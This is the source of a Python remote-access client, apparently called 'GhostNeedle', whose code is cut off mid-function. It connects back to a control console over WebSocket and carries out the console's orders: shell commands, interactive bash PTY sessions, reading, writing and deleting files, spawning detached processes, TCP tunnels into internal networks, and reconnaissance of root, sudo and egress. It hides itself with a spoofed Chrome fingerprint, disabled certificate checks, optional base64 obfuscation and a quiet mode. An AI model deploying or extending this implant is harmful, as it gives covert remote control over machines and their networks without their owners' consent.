#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
暗针 GhostNeedle · 客户端探针 (单文件, 纯标准库, 零依赖)
--------------------------------------------------------------
放进任意容器/机器执行即自动反连控制台, 不需要开放入站端口、不需要 SSH、
不需要面板 API key、不下载任何二进制。

能力:
  探测  info / sysinfo / net(批量 TCP 探测) / dns
  操作  cmd(同步命令) / sh(交互会话) / pty / ls / read / write / del / mkdir
  隧道  tcp_open / tcp_data / tcp_close  (控制台可借此把流量打进容器内网)
  保活  断线指数退避重连 + 心跳抖动 + 静默日志

环境变量或命令行参数:
  GH_HOST 控制台地址   GH_PORT 端口(默认 3150)   GH_PATH 信标路径
  GH_TOKEN 接入令牌    GH_TLS 1/0 是否 wss      GH_NAME 显示名
  GH_OBF  1 启用混淆(消息体 base64 包装)         GH_QUIET 1 静默
用法:
  python3 ghost.py --host 1.2.3.4 --port 3150 --token xxx
  GH_HOST=1.2.3.4 python3 ghost.py
"""
import os, sys, json, time, socket, ssl, struct, base64, subprocess, threading, random, select, platform, queue

# ---------------- 配置 ----------------
def _arg(name, default=""):
    a = sys.argv[1:]
    for i, v in enumerate(a):
        if v.startswith("--" + name + "="):
            return v.split("=", 1)[1]
        if v == "--" + name:
            nxt = a[i + 1] if i + 1 < len(a) else ""
            # 裸开关（--once --wait 20 / 结尾的 --obf）：不能让下一个 -- 开头的参数
            # 被当成它的值，否则 ONCE 变成 "--wait" 判假、OBF 变成 "" 关掉。
            if not nxt or nxt.startswith("--"):
                return "1"
            return nxt
    return default

HOST  = _arg("host",  os.environ.get("GH_HOST", ""))
PORT  = int(_arg("port", os.environ.get("GH_PORT", "3150")))
PATH  = _arg("path",  os.environ.get("GH_PATH", "/ws"))
TOKEN = _arg("token", os.environ.get("GH_TOKEN", ""))
TLS   = _arg("tls",   os.environ.get("GH_TLS", "0")) in ("1", "true", "yes")
NAME  = _arg("name",  os.environ.get("GH_NAME", "")) or socket.gethostname()
OBF   = _arg("obf",   os.environ.get("GH_OBF", "0")) in ("1", "true", "yes")
QUIET = _arg("quiet", os.environ.get("GH_QUIET", "0")) in ("1", "true", "yes")
ONCE  = _arg("once",  os.environ.get("GH_ONCE", "0")) in ("1", "true", "yes")
POLL  = int(_arg("poll", os.environ.get("GH_POLL", "0")))
WAIT  = float(_arg("wait", os.environ.get("GH_WAIT", "6")))
GVERSION = "ghost/1.5"
UA    = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def log(m):
    if not QUIET:
        try:
            print("[%s] %s" % (time.strftime("%H:%M:%S"), m), flush=True)
        except Exception:
            pass

# ---------------- 出网连接：固定地址族 ----------------
# vyce 实测会在 IPv4/IPv6 之间来回切，控制台按「来源 IP」算会话 id，于是同一台机
# 被算成两台（在线台数忽多忽少、旧会话还要等超时）。这里默认固定 IPv4：容器/小机器
# 几乎都有 v4 出口，行为稳定，身份也不再漂移。需要 v6 时设 GH_IPV6=1。
WANT_V6 = os.environ.get("GH_IPV6", "0") in ("1", "true", "yes")


def _connect_pinned(host, port, timeout=20):
    try:
        infos = socket.getaddrinfo(host, port, 0, socket.SOCK_STREAM)
    except Exception:
        return socket.create_connection((host, port), timeout=timeout)
    fams = (socket.AF_INET6, socket.AF_INET) if WANT_V6 else (socket.AF_INET, socket.AF_INET6)
    err = None
    for fam in fams:
        cand = [i for i in infos if i[0] == fam]
        if not cand:
            continue
        for info in cand:
            fa, st, pr, _, sa = info
            s = socket.socket(fa, st, pr)
            s.settimeout(timeout)
            try:
                s.connect(sa)
                # 内核保活：对端「悄悄消失」（容器被杀、隧道换边、NAT 表项过期）时，
                # 用户态看不出任何异常，socket 会一直阻塞到写缓冲塞满为止。实测探针
                # 就是这样「以为自己在线」，而控制台 120s 后判定掉线。开启后约 60s
                # 内核自己发探测包并断开，用户态立刻收到 EOF。
                try:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
                    for opt, val in (("TCP_KEEPIDLE", 30), ("TCP_KEEPINTVL", 10), ("TCP_KEEPCNT", 3)):
                        if hasattr(socket, opt):
                            s.setsockopt(socket.IPPROTO_TCP, getattr(socket, opt), val)
                except Exception:
                    pass
                return s
            except Exception as e:
                err = e
                try:
                    s.close()
                except Exception:
                    pass
    if err:
        raise err
    return socket.create_connection((host, port), timeout=timeout)


# ---------------- 极简 WebSocket 客户端 (含 TLS) ----------------
class RawWS:
    def __init__(self, host, port, path, tls=False, timeout=20):
        raw = _connect_pinned(host, port, timeout=timeout)
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=host)
        self.sock = raw
        self.lock = threading.Lock()
        key = base64.b64encode(os.urandom(16)).decode()
        # 握手头与自称的 Chrome UA 保持一致：缺 Chrome 应有的头本身就是"这不是浏览器"的特征。
        # 服务端不协商 permessage-deflate 时不会压缩，多带这个头是安全的。
        req = ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: Upgrade\r\n"
               "Upgrade: websocket\r\nSec-WebSocket-Key: %s\r\n"
               "Sec-WebSocket-Version: 13\r\n"
               "User-Agent: %s\r\n"
               "Accept: */*\r\n"
               "Accept-Language: zh-CN,zh;q=0.9,en;q=0.8\r\n"
               "Accept-Encoding: gzip, deflate, br\r\n"
               "Cache-Control: no-cache\r\n"
               "Pragma: no-cache\r\n"
               "Origin: %s://%s\r\n\r\n") % (
            path, host, key, UA, "https" if tls else "http", host)
        self.sock.sendall(req.encode())
        resp = b""
        while b"\r\n\r\n" not in resp:
            c = self.sock.recv(4096)
            if not c:
                raise ConnectionError("握手无响应")
            resp += c
        line = resp.split(b"\r\n")[0]
        if b" 101 " not in line:
            raise ConnectionError("握手被拒: " + line.decode(errors="replace"))
        self.buf = resp.split(b"\r\n\r\n", 1)[1]

    def _exact(self, n):
        while len(self.buf) < n:
            c = self.sock.recv(16384)
            if not c:
                raise ConnectionError("连接断开")
            self.buf += c
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def recv(self, timeout=60):
        self.sock.settimeout(timeout)
        while True:
            h = self._exact(2)
            op = h[0] & 0x0F
            ln = h[1] & 0x7F
            if ln == 126:
                ln = struct.unpack(">H", self._exact(2))[0]
            elif ln == 127:
                ln = struct.unpack(">Q", self._exact(8))[0]
            if h[1] & 0x80:
                mask = self._exact(4)
                data = bytearray()
                while len(data) < ln:
                    data += self._exact(min(ln - len(data), 1 << 20))
                data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
            else:
                data = self._exact(ln) if ln else b""
            if op == 8:
                raise ConnectionError("服务端关闭")
            if op == 9:   # ping -> pong
                self._frame(0x8A, data)
                continue
            if op in (1, 2):
                return data

    def _frame(self, opcode, data):
        mask = os.urandom(4)
        head = bytearray([0x80 | opcode])
        n = len(data)
        if n < 126:
            head.append(0x80 | n)
        elif n < 65536:
            head += b"\xFE" + struct.pack(">H", n)     # 0x80|126 掩码位与长度 126
        else:
            head += b"\xFF" + struct.pack(">Q", n)     # 0x80|127
        payload = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        with self.lock:
            self.sock.sendall(bytes(head) + mask + payload)

    def send_text(self, s):
        self._frame(0x81, s.encode())

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass

# ---------------- 消息编解码 (可选混淆) ----------------
def enc(obj):
    s = json.dumps(obj, ensure_ascii=False)
    if OBF:
        return "d=" + base64.b64encode(s.encode()).decode()
    return s

def dec(s):
    s = s.strip()
    if s.startswith("d="):
        return json.loads(base64.b64decode(s[2:]).decode())
    return json.loads(s)

_WS = None
_GEN = 0          # 会话代号：重连时自增，旧心跳线程见代号变化必须退出
_RECONNECTS = 0   # 断线重连累计次数（上报控制台，用来判断平台网络质量）
_LAST_ERR = ""    # 最后一次断连原因
_BOOT_TS = __import__("time").time()
_SEND_LOCK = threading.Lock()

def send(obj):
    try:
        if _WS:
            with _SEND_LOCK:
                _WS.send_text(enc(obj))
    except Exception:
        pass

# ---------------- 系统信息 ----------------
def _cpu_stat():
    try:
        with open("/proc/stat") as f:
            p = f.readline().split()[1:]
        vals = [int(x) for x in p]
        idle = vals[3] + (vals[4] if len(vals) > 4 else 0)
        return sum(vals), idle
    except Exception:
        return 0, 0

def _meminfo():
    total = avail = 0
    try:
        with open("/proc/meminfo") as f:
            for ln in f:
                if ln.startswith("MemTotal:"):
                    total = int(ln.split()[1]) * 1024
                elif ln.startswith("MemAvailable:"):
                    avail = int(ln.split()[1]) * 1024
    except Exception:
        pass
    # 容器 cgroup 限制优先, 与物理取小 (哨兵值 9e18 视为无限制)
    lim = None
    for p in ("/sys/fs/cgroup/memory.max", "/sys/fs/cgroup/memory/memory.limit_in_bytes"):
        try:
            v = open(p).read().strip()
            if v.isdigit() and int(v) < 9 * 10 ** 18:
                lim = int(v) if lim is None else min(lim, int(v))
        except Exception:
            continue
    if lim:
        total = min(total or lim, lim)
        avail = min(avail, total)   # 宿主可用量可能远大于容器上限
    return total, max(0, total - avail)   # 修: 老版本会算出负的 used

def _disk(path="/"):
    try:
        st = os.statvfs(path)
        return st.f_blocks * st.f_frsize, (st.f_blocks - st.f_bfree) * st.f_frsize
    except Exception:
        return 0, 0

def _uptime():
    try:
        return int(float(open("/proc/uptime").read().split()[0]))
    except Exception:
        return 0

def _load():
    try:
        return [round(float(x), 2) for x in open("/proc/loadavg").read().split()[:3]]
    except Exception:
        return [0, 0, 0]

def _os_name():
    """发行版名，形如 debian 12 / ubuntu 22.04。"""
    try:
        name = ver = ""
        for ln in open("/etc/os-release"):
            k, _, v = ln.strip().partition("=")
            v = v.strip().strip('"')
            if k == "ID":
                name = v
            elif k == "VERSION_ID":
                ver = v
        if not name:
            name = platform.system().lower()
        return (name + " " + ver).strip()[:24] or "linux"
    except Exception:
        try:
            return platform.system().lower() or "linux"
        except Exception:
            return "linux"

def _netdev():
    """返回 (rx_bytes, tx_bytes) 全机累计，跳过 lo。"""
    rx = tx = 0
    try:
        with open("/proc/net/dev") as f:
            lines = f.readlines()[2:]
        for ln in lines:
            if ":" not in ln:
                continue
            iface, data = ln.split(":", 1)
            if iface.strip() == "lo":
                continue
            p = data.split()
            if len(p) >= 9:
                rx += int(p[0])
                tx += int(p[8])
    except Exception:
        pass
    return rx, tx

_NET = {"rx": 0, "tx": 0, "rx_t": 0, "tx_t": 0}

def _net_snap():
    return {"rx": _NET["rx"], "tx": _NET["tx"], "rx_t": _NET["rx_t"], "tx_t": _NET["tx_t"]}

def _net_sample_loop():
    """每 2 秒采样 /proc/net/dev，差分出实时网速（EMA 平滑）。"""
    last_rx, last_tx = _netdev()
    last_t = time.time()
    while True:
        time.sleep(2)
        try:
            rx, tx = _netdev()
            now = time.time()
            dt = max(0.5, now - last_t)
            drx = max(0, rx - last_rx) / dt
            dtx = max(0, tx - last_tx) / dt
            _NET["rx"] = int(_NET["rx"] * 0.6 + drx * 0.4) if _NET["rx"] else int(drx)
            _NET["tx"] = int(_NET["tx"] * 0.6 + dtx * 0.4) if _NET["tx"] else int(dtx)
            _NET["rx_t"], _NET["tx_t"] = rx, tx
            last_rx, last_tx, last_t = rx, tx, now
        except Exception:
            pass

def sysinfo():
    total_mem, used_mem = _meminfo()
    dt, di = _cpu_stat()
    disk_t, disk_u = _disk("/")
    info = {
        "name": NAME, "host": socket.gethostname(), "platform": platform.platform(),
        "arch": platform.machine(), "py": platform.python_version(),
        "cpu_cores": os.cpu_count() or 1,
        "mem_total": total_mem, "mem_used": used_mem,
        "disk_total": disk_t, "disk_used": disk_u,
        "uptime": _uptime(), "load": _load(),
        "cwd": os.getcwd(), "pid": os.getpid(),
        "container": os.path.exists("/.dockerenv") or os.path.exists("/run/.containerenv"),
        "os": _os_name(),
    }
    try:
        info["user"] = os.getlogin()
    except Exception:
        info["user"] = os.environ.get("USER", "")
    # 容器/托管环境线索
    for d in ("/home/container", "/app", "/data"):
        if os.path.isdir(d):
            info.setdefault("dirs", []).append(d)
    try:
        with open("/proc/1/cmdline", "rb") as f:
            info["pid1"] = f.read().replace(b"\x00", b" ").decode(errors="replace")[:120]
    except Exception:
        pass
    return info

# ---------------- 能力矩阵 (现场实测, 不靠猜硬件参数) ----------------
def _run(cmd, timeout=6):
    try:
        p = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL)
        out, _ = p.communicate(timeout=timeout)
        return p.returncode, (out or b"").decode(errors="replace")
    except Exception as e:
        return 125, str(e)


def _tcp_ok(host, port, timeout=4):
    s = None
    try:
        s = socket.create_connection((host, port), timeout)
        return True
    except Exception:
        return False
    finally:
        if s:
            try:
                s.close()
            except Exception:
                pass


def _has(binname):
    c, o = _run("command -v %s 2>/dev/null" % binname, 4)
    return o.strip().splitlines()[0] if (c == 0 and o.strip()) else ""


def caps_matrix(deep=False):
    """返回实测能力 + 可行性判定。任何平台都能跑，绝不猜。"""
    free = {}
    for p in ("/", "/data", "/home/container", "/opt", "/var", "/tmp"):
        try:
            st = os.statvfs(p)
            free[p] = st.f_bavail * st.f_frsize
        except Exception:
            pass
    mem_total, mem_used = _meminfo()
    idc, ido = _run("id -un 2>/dev/null", 4)
    uid = os.geteuid()
    sudo_np = False
    if _has("sudo") and uid != 0:
        sudo_np = _run("sudo -n true", 5)[0] == 0
    root_ok = (uid == 0) or sudo_np
    pid1 = ""
    try:
        with open("/proc/1/cmdline", "rb") as f:
            pid1 = f.read().replace(b"\x00", b" ").decode(errors="replace").strip()[:120]
    except Exception:
        pass
    sysd_dir = os.path.isdir("/run/systemd/system")
    sysd_state = ""
    if _has("systemctl"):
        sysd_state = _run("systemctl is-system-running 2>&1 | head -1", 10)[1].strip()
    sysd_ok = bool(sysd_dir and sysd_state and sysd_state not in ("offline", "unknown")
                   and "Failed to connect" not in sysd_state)
    sup = [n for n in ("runit", "s6-svscan", "supervisord", "tini") if _has(n) or n in pid1]
    pkg = [m for m in ("apt-get", "apk", "dnf", "yum", "pacman", "zypper") if _has(m)]
    egress = {}
    for h, pt in (("deb.debian.org", 80), ("deb.debian.org", 443), ("github.com", 443),
                  ("mirrors.aliyun.com", 443), ("registry-1.docker.io", 443)):
        egress["%s:%d" % (h, pt)] = _tcp_ok(h, pt, 4)
    out_ok = any(egress.values())
    free_best = max([free.get(p, 0) for p in ("/", "/data", "/home/container", "/opt")] or [0])
    mem_mb = mem_total / 1048576.0
    virt = ("docker" if os.path.exists("/.dockerenv") else
            ("container" if os.path.exists("/run/.containerenv") else
             ("vm" if sysd_ok else "unknown")))
    d = {
        "uid": uid, "user": (ido.strip().splitlines() or [""])[0],
        "is_root": uid == 0, "sudo_nopass": sudo_np, "can_install": root_ok,
        "pid1": pid1, "systemd": sysd_ok, "systemd_state": sysd_state,
        "supervisors": sup, "virt": virt, "pkg": pkg,
        "nproc": os.cpu_count() or 1, "mem_mb": int(mem_mb),
        "swap_mb": int(_swap_bytes() / 1048576),
        "disk_free_gb": round(free_best / (1024.0 ** 3), 1),
        "disk_free": {k: round(v / (1024.0 ** 3), 1) for k, v in free.items()},
        "egress": egress,
    }
    if deep and "apt-get" in pkg and root_ok:
        c, o = _run("apt-get -o Acquire::http::Timeout=8 -o Acquire::Retries=0 "
                    "-o Acquire::ForceIPv4=true -s update 2>&1 | tail -3", 60)
        d["apt_probe_code"] = c
        d["apt_probe_tail"] = o.strip()[-200:]
        d["apt_usable"] = c == 0

    # ---- 判定 ----
    v = {}
    why = []
    if not root_ok:
        why.append("非 root 且无免密 sudo")
    if not sysd_ok:
        why.append("systemd 未运行")
    if not pkg:
        why.append("无包管理器")
    if not out_ok:
        why.append("无出网")
    if mem_mb < 1500:
        why.append("内存 %dMB<1500" % mem_mb)
    if free_best < 3 * 1024 ** 3:
        why.append("磁盘可用 %.1fG<3G" % (free_best / 1024.0 ** 3))
    v["baota"] = {"ok": not why, "why": why or ["满足 root+systemd+源可达+资源"]}
    v["1panel"] = {"ok": root_ok and out_ok and mem_mb >= 900,
                   "why": [] if (root_ok and out_ok and mem_mb >= 900) else ["需 root + 出网 + 内存≥900MB"]}
    v["node_binary"] = {"ok": out_ok or bool(_has("xray")),
                        "why": [] if (out_ok or _has("xray")) else ["无出网且本机无 xray"]}
    v["docker"] = {"ok": root_ok and (sysd_ok or bool(sup)) and out_ok and mem_mb >= 900,
                   "why": [] if (root_ok and (sysd_ok or sup) and out_ok and mem_mb >= 900)
                   else ["需 root + 守护器 + 镜像仓库可达 + 内存≥900MB"]}
    d["verdict"] = v
    return d


def _swap_bytes():
    try:
        with open("/proc/meminfo") as f:
            for ln in f:
                if ln.startswith("SwapTotal:"):
                    return int(ln.split()[1]) * 1024
    except Exception:
        pass
    return 0


# 首次注册用的精简信息 + 一句能力位
_CAPS = {"m": None, "probe": False}


def _bounded(fn, sec, default=None):
    """在守护线程里跑探测并限时等待。

    受限容器(平台禁出网/只放行白名单)里 DNS 与出网探测会长时间卡在
    socket.create_connection 上(connect 超时参数管不住 getaddrinfo)。
    原来 hello() 里串行跑 5 个探测,一旦卡死就永远发不出首帧 →
    控制台一直等 hello,节点显示离线,而进程其实活得好好的。
    所以:限时取值,超时就先用 pending 上线,后续心跳再补。
    """
    box = {}
    def _go():
        try:
            box["v"] = fn()
        except Exception as e:
            box["e"] = e
    t = threading.Thread(target=_go, daemon=True)
    t.start()
    t.join(sec)
    return box.get("v", default)


def _env_of(m):
    return {"verdict": {k: x["ok"] for k, x in m["verdict"].items()},
            "systemd": m["systemd"], "systemd_state": m["systemd_state"],
            "sudo_nopass": m["sudo_nopass"], "is_root": m["is_root"],
            "pkg": m["pkg"], "virt": m["virt"],
            "mem_mb": m["mem_mb"], "disk_free_gb": m["disk_free_gb"]}


def _warm_caps():
    """后台补算能力矩阵;算完缓存,重连时 hello 直接带上,不再卡第二次。"""
    if _CAPS["probe"]:
        return
    _CAPS["probe"] = True

    def _go():
        try:
            _CAPS["m"] = caps_matrix(False)
        except Exception:
            _CAPS["probe"] = False
    threading.Thread(target=_go, daemon=True).start()


def hello():
    i = sysinfo()
    i["caps"] = ["cmd", "sh", "pty", "file", "net", "tcp", "exec", "caps", "recon", "spawn", "wipe", "chmod", "mv", "cp", "zip", "unzip"]
    try:
        m = _CAPS["m"] or _bounded(lambda: caps_matrix(False), 6, None)
        if m:
            _CAPS["m"] = m
            i["env"] = _env_of(m)
        else:
            i["env"] = {"pending": True}
            _warm_caps()
    except Exception:
        pass
    i["v"] = GVERSION
    # 可观测性：把重连次数/最后一次断连原因上报给控制台，掉线根因不再靠猜
    i["rc"] = _RECONNECTS
    i["le"] = _LAST_ERR
    i["boot"] = int(_BOOT_TS)
    return i


# ---------------- 任务实现 ----------------
def run_cmd(cmd, timeout=30):
    try:
        p = subprocess.run(cmd, shell=True, timeout=timeout,
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        return p.returncode, p.stdout.decode(errors="replace")
    except subprocess.TimeoutExpired:
        return 124, "[执行超时 %ss] %s" % (timeout, cmd)
    except Exception as e:
        return 1, str(e)

def tcp_probe(host, port, timeout=5.0):
    t0 = time.time()
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        ms = int((time.time() - t0) * 1000)
        s.close()
        return {"host": host, "port": int(port), "ok": True, "ms": ms}
    except Exception as e:
        return {"host": host, "port": int(port), "ok": False,
                "ms": int((time.time() - t0) * 1000), "err": str(e)[:80]}

def dns_lookup(host):
    try:
        return {"host": host, "ips": sorted({r[4][0] for r in socket.getaddrinfo(host, None)}), "ok": True}
    except Exception as e:
        return {"host": host, "ok": False, "err": str(e)[:80]}

# 交互会话 (真 pty, 支持 tty 程序/Ctrl-C/窗口大小)
SESS = {}
SESS_FD = {}
SESS_LOCK = threading.Lock()

def sess_open(sid, cmd, cols=100, rows=30):
    import pty as _pty, fcntl, termios
    cwd = "/home/container" if os.path.isdir("/home/container") else os.getcwd()
    try:
        master, slave = _pty.openpty()
        try:
            fcntl.ioctl(master, termios.TIOCSWINSZ, struct.pack("HHHH", int(rows), int(cols), 0, 0))
        except Exception:
            pass
        env = dict(os.environ)
        env["TERM"] = "xterm-256color"
        p = subprocess.Popen(cmd or "/bin/bash -i", shell=True, stdin=slave,
                             stdout=slave, stderr=slave, cwd=cwd,
                             preexec_fn=os.setsid, close_fds=True, env=env, bufsize=0)
        os.close(slave)
    except Exception as e:
        send({"t": "out", "sid": sid, "d": "启动失败: %s\r\n" % e})
        return
    with SESS_LOCK:
        SESS[sid] = p
        SESS_FD[sid] = master
    send({"t": "out", "sid": sid, "d": "[会话已开 sid=%s]\r\n" % sid})

    def pump():
        while True:
            try:
                r, _, _ = select.select([master], [], [], 1.0)
                if r:
                    d = os.read(master, 4096)
                    if not d:
                        break
                    send({"t": "out", "sid": sid, "d": d.decode(errors="replace")})
                elif p.poll() is not None:
                    break
            except Exception:
                break
        send({"t": "out", "sid": sid, "d": "\r\n[会话结束]\r\n"})
        with SESS_LOCK:
            SESS.pop(sid, None)
            SESS_FD.pop(sid, None)
        try:
            os.close(master)
        except Exception:
            pass

    threading.Thread(target=pump, daemon=True).start()

# TCP 隧道 (控制台把流量打进容器可达的网络)
TCP = {}
TCP_LOCK = threading.Lock()
# tcp_data 由多个工人线程并发取任务：同一 sid 的两次 sendall 会交错/乱序，
# 字节流一乱就是 TLS bad_record_mac（客户端报错）。按 sid 排队，只让一个工人当 drainer。
TCPQ = {}


def _tcp_write(sid, data):
    with TCP_LOCK:
        s = TCP.get(sid)
        if not s:
            return
        q = TCPQ.get(sid)
        if q is None:
            q = [[], False]
            TCPQ[sid] = q
        q[0].append(data)
        if q[1]:
            return
        q[1] = True
    while True:
        with TCP_LOCK:
            if not q[0]:
                q[1] = False
                return
            d = q[0].pop(0)
        try:
            s.sendall(d)
        except Exception:
            with TCP_LOCK:
                q[0] = []
                q[1] = False
            return


def tcp_open(sid, host, port):
    try:
        s = socket.create_connection((host, int(port)), timeout=10)
    except Exception as e:
        send({"t": "tcp_closed", "sid": sid, "err": str(e)[:100]})
        return
    with TCP_LOCK:
        TCP[sid] = s
    send({"t": "tcp_ready", "sid": sid})

    def pump():
        try:
            while True:
                r, _, _ = select.select([s], [], [], 1.0)
                if not r:
                    with TCP_LOCK:
                        if sid not in TCP:
                            break
                    continue
                d = s.recv(16384)
                if not d:
                    break
                send({"t": "tcp_data", "sid": sid, "d": base64.b64encode(d).decode()})
        except Exception:
            pass
        with TCP_LOCK:
            TCP.pop(sid, None)
            TCPQ.pop(sid, None)
        try:
            s.close()
        except Exception:
            pass
        send({"t": "tcp_closed", "sid": sid})

    threading.Thread(target=pump, daemon=True).start()

def handle(task):
    t = task.get("t")
    k = task.get("k")
    try:
        if t == "cmd":
            code, out = run_cmd(task.get("cmd", ""), int(task.get("timeout", 30)))
            send({"t": "res", "k": k, "code": code, "out": out[:300000]})
        elif t == "info":
            send({"t": "res", "k": k, "ok": True, "info": sysinfo()})
        elif t == "caps":
            send({"t": "res", "k": k, "ok": True,
                  "caps": caps_matrix(bool(task.get("deep", 0)))})
        elif t == "net":
            res = [tcp_probe(x.get("host"), x.get("port", 443), x.get("timeout", 5))
                   for x in task.get("targets", [])][:40]
            send({"t": "res", "k": k, "ok": True, "result": res})
        elif t == "dns":
            send({"t": "res", "k": k, "ok": True, "result": dns_lookup(task.get("host", ""))})
        elif t == "ls":
            d = task.get("dir") or "/"
            items = []
            for n in sorted(os.listdir(d), key=lambda x: x.lower())[:500]:
                full = os.path.join(d, n)
                try:
                    st = os.lstat(full)
                    items.append({"n": n, "dir": os.path.isdir(full),
                                  "size": 0 if os.path.isdir(full) else st.st_size,
                                  "mode": oct(st.st_mode & 0o777)[2:]})
                except Exception:
                    items.append({"n": n, "dir": False, "size": 0, "mode": ""})
            send({"t": "res", "k": k, "ok": True, "dir": d, "items": items})
        elif t == "read":
            fp = task.get("file", "")
            if os.path.getsize(fp) > 800000:
                raise Exception("文件超过 800KB")
            with open(fp, "rb") as f:
                send({"t": "res", "k": k, "ok": True, "file": fp,
                      "content": f.read().decode(errors="replace")})
        elif t == "write":
            fp = task.get("file", "")
            raw = base64.b64decode(task["b64"]) if task.get("b64") else task.get("content", "").encode()
            d = os.path.dirname(fp)
            if d and not os.path.isdir(d):
                os.makedirs(d, exist_ok=True)
            with open(fp, "wb") as f:
                f.write(raw)
            os.chmod(fp, int(task.get("mode", "644"), 8))
            send({"t": "res", "k": k, "ok": True, "size": os.path.getsize(fp)})
        elif t == "del":
            p = task.get("file", "")
            if os.path.isdir(p):
                import shutil
                shutil.rmtree(p)
            else:
                os.remove(p)
            send({"t": "res", "k": k, "ok": True})
        elif t == "mkdir":
            os.makedirs(task.get("dir", ""), exist_ok=True)
            send({"t": "res", "k": k, "ok": True})
        elif t == "chmod":
            fp = task.get("file", "")
            os.chmod(fp, int(task.get("mode", "644"), 8))
            send({"t": "res", "k": k, "ok": True, "file": fp, "mode": "%o" % (os.stat(fp).st_mode & 0o7777)})
        elif t in ("mv", "cp"):
            src = task.get("file", ""); dst = task.get("to", "")
            if not src or not dst:
                raise Exception("需要 file 与 to")
            import shutil
            if t == "mv":
                try:
                    os.rename(src, dst)
                except OSError:
                    shutil.move(src, dst)
            elif os.path.isdir(src):
                shutil.copytree(src, dst, dirs_exist_ok=True)
            else:
                shutil.copy2(src, dst)
            send({"t": "res", "k": k, "ok": True, "file": src, "to": dst})
        elif t == "zip":
            # 参照 Kisama_agent docs/API.MD 端点 12.1：把文件/目录打包为 zip
            import zipfile
            src = task.get("file", "")
            if not src or not os.path.exists(src):
                raise Exception("路径不存在: %s" % src)
            dst = task.get("to") or (src.rstrip("/") + ".zip")
            if os.path.abspath(dst) == os.path.abspath(src):
                raise Exception("压缩包不能等于源路径")
            n = 0
            with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as z:
                if os.path.isdir(src):
                    root = os.path.basename(src.rstrip("/"))
                    for dirpath, dirnames, filenames in os.walk(src):
                        for fn in filenames:
                            full = os.path.join(dirpath, fn)
                            z.write(full, root + "/" + os.path.relpath(full, src)); n += 1
                else:
                    z.write(src, os.path.basename(src)); n += 1
            send({"t": "res", "k": k, "ok": True, "file": dst, "entries": n, "size": os.path.getsize(dst)})
        elif t == "unzip":
            # 参照 Kisama_agent docs/API.MD 端点 12.2：解压（zip-slip 防护，加密/越界条目计入 skipped）
            import zipfile, shutil
            src = task.get("file", "")
            if not src or not os.path.exists(src):
                raise Exception("文件不存在: %s" % src)
            dst = task.get("dir") or os.path.dirname(os.path.abspath(src))
            root = os.path.realpath(dst)
            os.makedirs(root, exist_ok=True)
            ok = skipped = total = 0
            names = []
            with zipfile.ZipFile(src) as z:
                for zi in z.infolist():
                    total += 1
                    nm = zi.filename
                    if zi.is_dir():
                        continue
                    if ".." in nm or nm.startswith("/") or (zi.flag_bits & 1):
                        skipped += 1; continue
                    tgt = os.path.realpath(os.path.join(root, nm))
                    if not (tgt == root or tgt.startswith(root + os.sep)):
                        skipped += 1; continue
                    os.makedirs(os.path.dirname(tgt), exist_ok=True)
                    with z.open(zi) as fsrc, open(tgt, "wb") as fdst:
                        shutil.copyfileobj(fsrc, fdst)
                    ok += 1
                    if len(names) < 200:
                        names.append(nm)
            send({"t": "res", "k": k, "ok": True, "dir": dst, "extracted": ok,
                  "skipped": skipped, "total": total, "names": names})
        elif t == "spawn":
            # 后台常驻：start_new_session 脱离探针进程组，探针重启后进程仍在（搭节点/保活/守护用）
            scmd = task.get("cmd", "")
            if not scmd:
                raise Exception("需要 cmd")
            slog = task.get("log") or os.path.join(os.path.dirname(os.path.abspath(__file__)), ".gh_spawn.log")
            sfd = open(slog, "ab")
            sp = subprocess.Popen(["/bin/sh", "-c", scmd], stdin=subprocess.DEVNULL, stdout=sfd, stderr=sfd,
                                  cwd=task.get("cwd") or None, start_new_session=True,
                                  env=dict(os.environ, **(task.get("env") or {})))
            sfd.close()
            send({"t": "res", "k": k, "ok": True, "pid": sp.pid, "log": slog})
        elif t == "recon":
            # 搭节点可行性全量探测：二进制 / 可写目录 / 出站可达性（含 CF 7844）/ 出口 IP / 限制 / 保活手段
            import shutil as _sh
            r = {"ts": int(time.time() * 1000), "host": socket.gethostname(), "platform": sys.platform,
                 "python": sys.version.split()[0]}
            want = ["node", "python3", "python", "curl", "wget", "bash", "setsid", "nohup", "crontab", "systemctl",
                    "xray", "sing-box", "cloudflared", "go", "gcc", "busybox", "tar", "unzip", "nc", "openssl",
                    "pm2", "supervisorctl"]
            r["bins"] = {b: _sh.which(b) for b in want if _sh.which(b)}
            r["dirs"] = {}
            for d in ["/tmp", "/home/container", "/app", "/data", os.getcwd()]:
                if os.path.exists(d):
                    r["dirs"][d] = 1 if os.access(d, os.W_OK) else 0
                else:
                    r["dirs"][d] = -1
            r["limits"] = {"uid": os.getuid(), "cwd": os.getcwd(), "pid1": "", "cgroup": ""}
            try:
                r["limits"]["pid1"] = open("/proc/1/cmdline", "rb").read().replace(b"\0", b" ").decode("utf8", "ignore")[:120]
                r["limits"]["cgroup"] = open("/proc/1/cgroup").read().replace("\n", " ")[:120]
            except Exception:
                pass
            try:
                srv = socket.socket(); srv.bind(("0.0.0.0", 0)); r["limits"]["listen"] = srv.getsockname()[1] > 0; srv.close()
            except Exception as e:
                r["limits"]["listen"] = "err:" + str(e)[:60]
            eg = []
            for h, p in [("1.1.1.1", 443), ("8.8.8.8", 53), ("104.16.0.1", 443), ("104.16.0.1", 7844),
                         ("github.com", 443), ("raw.githubusercontent.com", 443), ("cloudflare.com", 443)]:
                t0 = time.time(); ok = False; err = ""
                try:
                    s = socket.create_connection((h, p), 4); s.close(); ok = True
                except Exception as e:
                    err = str(e)[:60]
